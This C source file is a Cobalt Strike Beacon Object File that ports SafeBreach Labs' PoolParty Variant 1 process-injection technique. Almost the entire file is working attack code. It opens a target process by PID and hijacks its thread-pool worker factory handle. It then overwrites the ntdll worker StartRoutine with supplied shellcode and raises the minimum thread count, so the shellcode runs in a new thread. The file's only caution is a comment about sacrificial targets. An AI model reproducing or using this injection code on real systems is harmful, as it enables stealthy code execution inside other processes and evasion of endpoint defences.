/*
 * Varient_1.c — PoolParty Variant 1: Worker Factory StartRoutine Overwrite.
 * C BOF port of SafeBreach Labs' PoolParty (Alon Leviev, BSD 3-Clause).
 *
 * WARNING: patches code at target worker factory StartRoutine (ntdll worker thread
 * routine) inside the target process and raises minimum worker count to force a
 * new worker thread to start at our shellcode. Use on sacrificial / isolated targets
 * where touching ntdll code page of that one process is acceptable.
 */
#include <windows.h>
#include "PoolPartyBof.h"

WINBASEAPI BOOL WINAPI KERNEL32$VirtualProtectEx(HANDLE hProcess, LPVOID lpAddress, SIZE_T dwSize, DWORD flNewProtect, PDWORD lpflOldProtect);
WINBASEAPI BOOL WINAPI KERNEL32$CloseHandle(HANDLE hObject);

typedef NTSTATUS (NTAPI* _NtSetInformationWorkerFactory)(HANDLE, ULONG, PVOID, ULONG);
typedef NTSTATUS (NTAPI* _ZwSetIoCompletion)(HANDLE, PVOID, PVOID, NTSTATUS, ULONG_PTR);

static HANDLE v1_hWorkerFactory = NULL;

static int v1_qwf(HANDLE wf, WORKER_FACTORY_BASIC_INFORMATION *outInfo) {
    _NtQueryInformationWorkerFactory q = (_NtQueryInformationWorkerFactory)(GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryInformationWorkerFactory"));
    if (!q) return 0;
    ULONG rl = 0;
    return q(wf, (QUERY_WORKERFACTORYINFOCLASS)7 /*WorkerFactoryBasicInformation*/, outInfo, sizeof(*outInfo), &rl) >= 0;
}

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);
    m_dwTargetPid = BeaconDataInt(&parser);
    m_cShellcode = BeaconDataExtract(&parser, &m_szShellcodeSize);
    BeaconPrintf(CALLBACK_OUTPUT, "[INFO] 	PoolParty V1 (WorkerFactory StartRoutine overwrite) pid=%d sc=%dB", m_dwTargetPid, m_szShellcodeSize);
    BeaconPrintf(CALLBACK_OUTPUT, "[WARN] 	V1 patches worker start routine code page in target process — experimental/sacrificial targets");

    m_p_hTargetPid = GetTargetProcessHandle();
    if (!m_p_hTargetPid) { BeaconPrintf(CALLBACK_ERROR, "[INFO] 	OpenProcess failed gle=%d", GetLastError()); return; }

    v1_hWorkerFactory = HijackProcessHandle((PWSTR)L"TpWorkerFactory\0", m_p_hTargetPid, WORKER_FACTORY_ALL_ACCESS);
    if (!v1_hWorkerFactory) { BeaconPrintf(CALLBACK_ERROR, "[INFO] 	Could not duplicate TpWorkerFactory handle (pool not initialized?)"); KERNEL32$CloseHandle(m_p_hTargetPid); return; }

    WORKER_FACTORY_BASIC_INFORMATION wfi;
    memset(&wfi, 0, sizeof(wfi));
    if (!v1_qwf(v1_hWorkerFactory, &wfi) || !wfi.StartRoutine) {
        BeaconPrintf(CALLBACK_ERROR, "[INFO] 	NtQueryInformationWorkerFactory failed"); KERNEL32$CloseHandle(v1_hWorkerFactory); KERNEL32$CloseHandle(m_p_hTargetPid); return;
    }

    LPVOID startRoutine = wfi.StartRoutine;
    DWORD oldp = 0;
    if (!KERNEL32$VirtualProtectEx(m_p_hTargetPid, startRoutine, m_szShellcodeSize, PAGE_EXECUTE_READWRITE, &oldp)) {
        BeaconPrintf(CALLBACK_ERROR, "[INFO] 	VirtualProtectEx on StartRoutine failed gle=%d", GetLastError());
        KERNEL32$CloseHandle(v1_hWorkerFactory); KERNEL32$CloseHandle(m_p_hTargetPid); return;
    }
    if (!KERNEL32$WriteProcessMemory(m_p_hTargetPid, startRoutine, m_cShellcode, m_szShellcodeSize, NULL)) {
        BeaconPrintf(CALLBACK_ERROR, "[INFO] 	WriteProcessMemory StartRoutine failed gle=%d", GetLastError());
        KERNEL32$CloseHandle(v1_hWorkerFactory); KERNEL32$CloseHandle(m_p_hTargetPid); return;
    }
    KERNEL32$VirtualProtectEx(m_p_hTargetPid, startRoutine, m_szShellcodeSize, PAGE_EXECUTE_READ, &oldp);

    ULONG minThreads = wfi.TotalWorkerCount + 4;
    if (minThreads < 4) minThreads = 4;
    _NtSetInformationWorkerFactory setWf = (_NtSetInformationWorkerFactory)(GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtSetInformationWorkerFactory"));
    if (setWf) {
        NTSTATUS st = setWf(v1_hWorkerFactory, 4 /*WorkerFactoryThreadMinimum*/, &minThreads, sizeof(ULONG));
        BeaconPrintf(CALLBACK_OUTPUT, "[INFO] 	Set WorkerFactoryThreadMinimum=%lu status=%lx", (unsigned long)minThreads, (unsigned long)st);
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[INFO] 	PoolParty V1 completed.");
    KERNEL32$CloseHandle(v1_hWorkerFactory);
    KERNEL32$CloseHandle(m_p_hTargetPid);
}
